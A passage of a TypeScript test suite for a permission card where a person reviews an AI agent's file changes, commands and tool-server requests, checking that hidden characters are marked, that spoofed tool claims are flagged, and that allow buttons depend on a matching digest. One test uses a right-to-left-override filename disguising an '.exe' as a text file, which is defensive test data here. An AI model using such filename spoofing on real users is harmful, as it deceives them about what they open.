    const input = '{"changes":[{"path":"/home/ada/code/shop-api/a.md","kind":{"type":"update","move_path":"/home/ada/code/shop-api/b.md"},"diff":"-a\\n+b\\n","unified":{"hunks":2,"note":"new"}}],"reason":null}'
    const s = shownInput(entryFor('fileChange', input), enc(input))
    expect(s.exact).toBe(true)
    expect(s.rows.map((r) => r.key)).toEqual(['changes', 'reason'])
    expect(s.rows[0]!.value).toEqual(
      arr(obj(['path', text('/home/ada/code/shop-api/a.md')], ['kind', obj(['type', text('update')], ['move_path', text('/home/ada/code/shop-api/b.md')])], ['unified', obj(['hunks', json('2')], ['note', text('new')])], ['diff', text('-a\n+b\n')])),
    )
    expect(s.rows[1]!.value).toEqual(json('null'))
  })

  it('marksEveryStringDrawn: a character not shown as typed in a nested string, or in a nested name, is a mark, and the card says so', () => {
    const rlo = String.fromCodePoint(0x202e)
    const zw = String.fromCodePoint(0x200b)
    const plain = markValue(shownValue({ obj: [['a', 'b\nc']] }))
    expect(plain.hidden).toBe(false)
    const inText = markValue(shownValue({ obj: [['a', [`ok${rlo}txt.exe`]]] }))
    expect(inText.hidden).toBe(true)
    const marks = JSON.stringify(inText.value)
    expect(marks).toContain(JSON.stringify({ mark: esc('202E'), code: 0x202e }))
    expect(marks).not.toContain(rlo)
    expect(markValue(shownValue({ obj: [[`pa${zw}th`, 'x']] })).hidden).toBe(true)
    // A line past a bound is marked too.
    expect(markValue({ kind: 'line', text: `"a${rlo}"` }).hidden).toBe(true)
    // The card counts a row's nested marks with the rest.
    expect(cardSrc).toContain('value: tree ? { pieces: [], hidden: tree.hidden } : markWhole(r.text)')
    expect(cardSrc).toContain('rows.some((r) => r.key.hidden || r.value.hidden)')
  })

  it('countsAsBefore: a nested input is short by its canonical line, as before it was drawn member by member, so it takes no press more', () => {
    const small = '{"filter":{"state":"open"}}'
    expect(shownInput(entryFor('mcp__github__list_issues', small), enc(small)).whole).toBe(true)
    // A file change of one short file, drawn whole at once as before: its row's name and its one canonical line.
    const one = JSON.stringify({ changes: [{ path: '/home/ada/code/shop-api/notes.txt', kind: { type: 'update' }, diff: '@@ -1,0 +1,1 @@\n+gamma\n' }] })
    expect(shownInput(entryFor('fileChange', one), enc(one)).whole).toBe(true)
    // A long one is a line the person opens, as before.
    const long = JSON.stringify({ changes: [{ path: '/home/ada/code/shop-api/notes.txt', kind: { type: 'update' }, diff: 'x'.repeat(SHORT_ROW_CHARS * SHORT_INPUT_ROWS) }] })
    expect(shownInput(entryFor('fileChange', long), enc(long)).whole).toBe(false)
  })
})

describe("a request a tool server passes on, and an answer for the session", () => {
  /** A server's request's one object and its entry, the digest the session's. */
  function serverEntry(o: Record<string, unknown> = {}) {
    const input = JSON.stringify({ arguments: { section: 'limits' }, message: 'Allow the tool?', server: 'conductor', tool: 'Bash' })
    return { input, entry: { ...entryFor('Bash', input), plain: 'server', permissionKind: 'server' as const, server: 'conductor', message: 'Allow the tool?', ...o } }
  }

  it('saysWhoTheProgramRegisteredAndMarksTheRestAsClaims: "Tool server <server> asks", its tool, message and arguments under "It says:", never words read off the claimed tool', () => {
    expect(plainWords('server')).toBe("Allow a tool server's request?")
    // A server that says its tool is Bash gets no "Run a command?".
    const { input, entry } = serverEntry()
    expect(plainWords(entry.plain)).not.toBe('Run a command?')
    const shown = shownInput(entry, enc(input))
    expect(shown.exact).toBe(true)
    expect(shown.rows.map((r) => r.key)).toEqual(['arguments', 'message', 'server', 'tool'])
    expect(src).toContain("const serverKind = computed(() => props.entry.permissionKind === 'server')")
    expect(src).toMatch(/<h3 v-if="serverKind && serverName\.pieces\.length"[^>]*data-permission-server>\{\{ SERVER_HEAD\.before \}\}<code class="break-all [^"]*font-mono[^"]*"><MarkedText :pieces="serverName\.pieces" \/><\/code>\{\{ SERVER_HEAD\.after \}\}<\/h3>/)
    // Where the entry keeps no name (a request not shown), the kind alone.
    expect(src).toMatch(/<h3 v-else-if="serverKind"[^>]*data-permission-server>A tool server asks<\/h3>/)
    expect(cardSrc).toContain("const server = markHidden(input?.rows.find((r) => r.key === 'server')?.text ?? entry.server ?? '')")
    // "It says:" only above the rows it marks: never alone on a card.
    expect(src).toMatch(/<p v-if="serverKind && drawn"[^>]*data-permission-claims>It says:<\/p>/)
    expect(cardSrc).toContain("const shown = serverKind ? SERVER_ROWS.flatMap((k) => all.filter((r) => r.key === k)) : all")
    // Drawn whole as soon as it is read, its hidden characters marked; no message to the agent with a refusal.
    expect(src).toContain('const short = computed(() => !!input.value && (input.value.whole || serverKind.value))')
    expect(cardSrc).toContain('|| server.hidden')
    expect(src).toMatch(/<UInput v-if="asksMessage"/)
    // Its end lines: accepted or refused, never "allowed once".
    expect(permissionEnd({ state: 'allowed', byName: 'Nate', permissionKind: 'server' })).toBe('Allowed by Nate.')
    expect(permissionEnd({ state: 'denied', byName: 'Nate', permissionKind: 'server' })).toBe('Denied by Nate.')
    expect(permissionEnd({ state: 'withdrawn', why: 'The turn ended before this request was answered.', permissionKind: 'server' })).toBe('The turn ended before this request was answered.')
  })

  it('anAnsweredRequestOpensWhatWasShown: once answered, its head is the fold that reads the kept input and draws the tool, the message and the arguments whole under "It says:", whatever its summary holds; one refused unshown has no fold', () => {
    // An answered server's request has no summary line to open from.
    const { input, entry } = serverEntry({ state: 'allowed', summary: '{"arguments":{"section":"limits"},"message":"Allow the tool?","server":"conductor","tool":"Bash"}' })
    expect(summaryLine(entry)).toBe('')
    // Its head is the control: a button with its chevron before the name, closed until pressed, independent of the summary line;
    // where no name is kept (a request refused unshown) the head is plain and nothing opens.
    expect(src).toContain('const closedServer = computed(() => serverKind.value && !open.value)')
    expect(src).toContain('const foldHead = computed(() => closedServer.value && serverName.value.pieces.length > 0)')
    expect(src).toMatch(
      /<component\s+:is="foldHead \? 'button' : 'div'"\s+:type="foldHead \? 'button' : undefined"[^>]*:aria-expanded="foldHead \? opened : undefined"\s+:data-permission-claims-opens="foldHead \|\| undefined"\s+@click="foldHead && toggleClaims\(\)"\s*>\s*<span v-if="open"[^>]*\/>\s*<UIcon v-if="foldHead" :name="opened \? 'i-lucide-chevron-down' : 'i-lucide-chevron-right'"/,
    )
    expect(src).not.toContain('data-permission-claims data-permission-claims-opens')
    expect(src).not.toMatch(/v-if="closedServer[^"]*line/)
    // Pressed, it reads the kept input (once) and opens; pressed again, it closes.
    expect(src).toMatch(/async function toggleClaims\(\) \{\s*if \(!input\.value\) await load\(\)\s*opened\.value = !opened\.value\s*\}/)
    // Answered, what was shown is drawn only once opened; open, as soon as it is read.
    expect(src).toContain('const drawn = computed(() => !!input.value && (closedServer.value ? opened.value : short.value || opened.value))')
    expect(src).toMatch(/<dl v-if="drawn && input"[^>]*data-permission-whole/)
    // What it draws: the tool, the message and the arguments whole, in the card's order, under "It says:"; a read that fails says so.
    const shown = shownInput(entry, enc(input))
    const rows = SERVER_ROWS.flatMap((k) => shown.rows.filter((r) => r.key === k))
    expect(rows.map((r) => [r.key, r.text])).toEqual([
      ['tool', 'Bash'],
      ['message', 'Allow the tool?'],
      ['arguments', shown.rows.find((r) => r.key === 'arguments')!.text],
    ])
    expect(rows[2]!.text).toContain('limits')
    expect(src).toMatch(/<p v-if="readError && \(open \|\| opened\)"/)
  })

  it('saysWhatADenyDoes: a deny that also stops the turn says so on its button; where a deny carries no message the field is not drawn, and nothing typed is sent', () => {
    expect(src).toContain("const denyStops = computed(() => !serverKind.value && props.entry.denyStopsTurn === true)")
    expect(src).toContain("const asksMessage = computed(() => !serverKind.value && props.entry.denyNoMessage !== true)")
    // The field, its bound's line and the bound's hold on Deny exist only where a message goes with the deny.
    expect(src.match(/<UInput /g)).toHaveLength(1)
    expect(src).toMatch(/<UInput v-if="asksMessage" v-model="message"[^>]*data-permission-message \/>/)
    expect(src).toMatch(/<p v-if="asksMessage && tooLong"[^>]*data-permission-message-long>/)
    expect(src).toContain(":disabled=\"sending || (asksMessage && tooLong)\"")
    expect(src).toContain("const words = asksMessage.value ? message.value.trim() : ''")
    expect(src).toContain("...(choice === 'deny' && words ? { message: words } : {}),")
    expect(src).toContain(":label=\"denyStops ? 'Deny and stop turn' : 'Deny'\"")
  })

  it('saysTheFolderOnce: a command whose input holds the same folder as its request draws no folder row, and counts none; a different one keeps both', () => {
    const cmd = '{"command":"npm run migrate","cwd":"/work/shop-api"}'
    const same = shownInput({ ...entryFor('commandExecution', cmd), cwd: '/work/shop-api' }, enc(cmd))
    const other = shownInput({ ...entryFor('commandExecution', cmd), cwd: '/work/shop-api/' }, enc(cmd))
    expect(same.whole).toBe(true)
    // One row fewer counted where the folder is said once (each row a name and a value).
    const bulky = '{"command":"a\\nb\\nc\\nd","cwd":"/w"}'
    expect(shownInput({ ...entryFor('commandExecution', bulky), cwd: '/w' }, enc(bulky)).whole).toBe(true)
    expect(shownInput({ ...entryFor('commandExecution', bulky), cwd: '/x' }, enc(bulky)).whole).toBe(false)
    expect(other.rows.find((r) => r.key === 'cwd')!.text).toBe('/work/shop-api')
    expect(cardSrc).toContain("const cwdSaid = !!entry.cwd && all.some((r) => r.key === 'cwd' && r.text === entry.cwd)")
    expect(cardSrc).toContain('const cwd = entry.cwd && !cwdSaid ? markWhole(entry.cwd) : null')
  })

  it('heldToAllowsChecks: Allow for this chat is drawn only where the request offers it, and is offered exactly when Allow once is: the input read whole, drawn, seen from its start to its end, its digest computed here equal to the request\'s', () => {
    expect(src).toContain("const offersSession = computed(() => !!props.entry.offersSession && (props.entry.choices ?? []).includes('allow_session'))")
    expect(src).toMatch(/<UButton label="Allow for this chat" size="sm" color="neutral" variant="outline" :disabled="!allowable"[^>]*data-permission-allow-session @click="send\('allow_session'\)"/)
    // Allow once and Deny stand where they stand on every card; the third answer is on a row of its own after them, its line beside
    // it (below where the row is narrow).
    expect(src).toMatch(/<div class="flex flex-wrap items-center gap-2" data-permission-buttons>\s*<!--[^]*?-->\s*<UButton [^>]*data-permission-allow @click="send\('allow_once'\)" \/>\s*<UButton :label="denyStops \? 'Deny and stop turn' : 'Deny'"[^>]*data-permission-deny[^>]*\/>\s*<\/div>\s*<!--[^]*?-->\s*<div v-if="offersSession"[^>]*data-permission-session-row>\s*<UButton label="Allow for this chat"/)
    // Before the input has loaded, before a long change is opened, with a digest that does not match, after a withdrawal: allowable
    // is false, and send returns before anything is sent.
    expect(src).toContain('const allowable = computed(() => open.value && props.canAnswer && !!props.entry.tool && !!input.value?.exact && wholeDrawn.value && !sending.value)')
    expect(src).toContain('if (grants && (!allowable.value || !input.value)) return')
    expect(src).toContain("if (choice === 'allow_session' && !offersSession.value) return")
    const change = '{"changes":[{"diff":"-a\\n+b\\n","kind":{"type":"update"},"path":"/work/x"}]}'
    expect(shownInput({ ...entryFor('fileChange', change), inputSha256: '0'.repeat(64) }, enc(change)).exact).toBe(false)
    // Its line says how far it reaches.
    expect(SESSION_GRANT).toBe('Allows any later change to these files, in this chat only.')
    expect(src).toMatch(/data-permission-allow-session @click="send\('allow_session'\)" \/>\s*<p class="[^"]*basis-60[^"]*" data-permission-session-grant>\{\{ SESSION_GRANT \}\}<\/p>/)
    // A choice of its own on the wire, never allow_once in its place; its end line.
    expect(permissionAnswerValid({ question: 'q1', call: 'c', sha256: '0'.repeat(64), choice: 'allow_session' })).toBe(true)
    expect(src).toContain("send('allow_session')")
    expect(permissionEnd({ state: 'allowedSession', byName: 'Nate' })).toBe('Allowed for this chat by Nate.')
    // A page that knows no third state shows the request closed, with no line of how.
    expect(permissionEnd({ state: 'somethingNew' })).toBe('')
  })
})
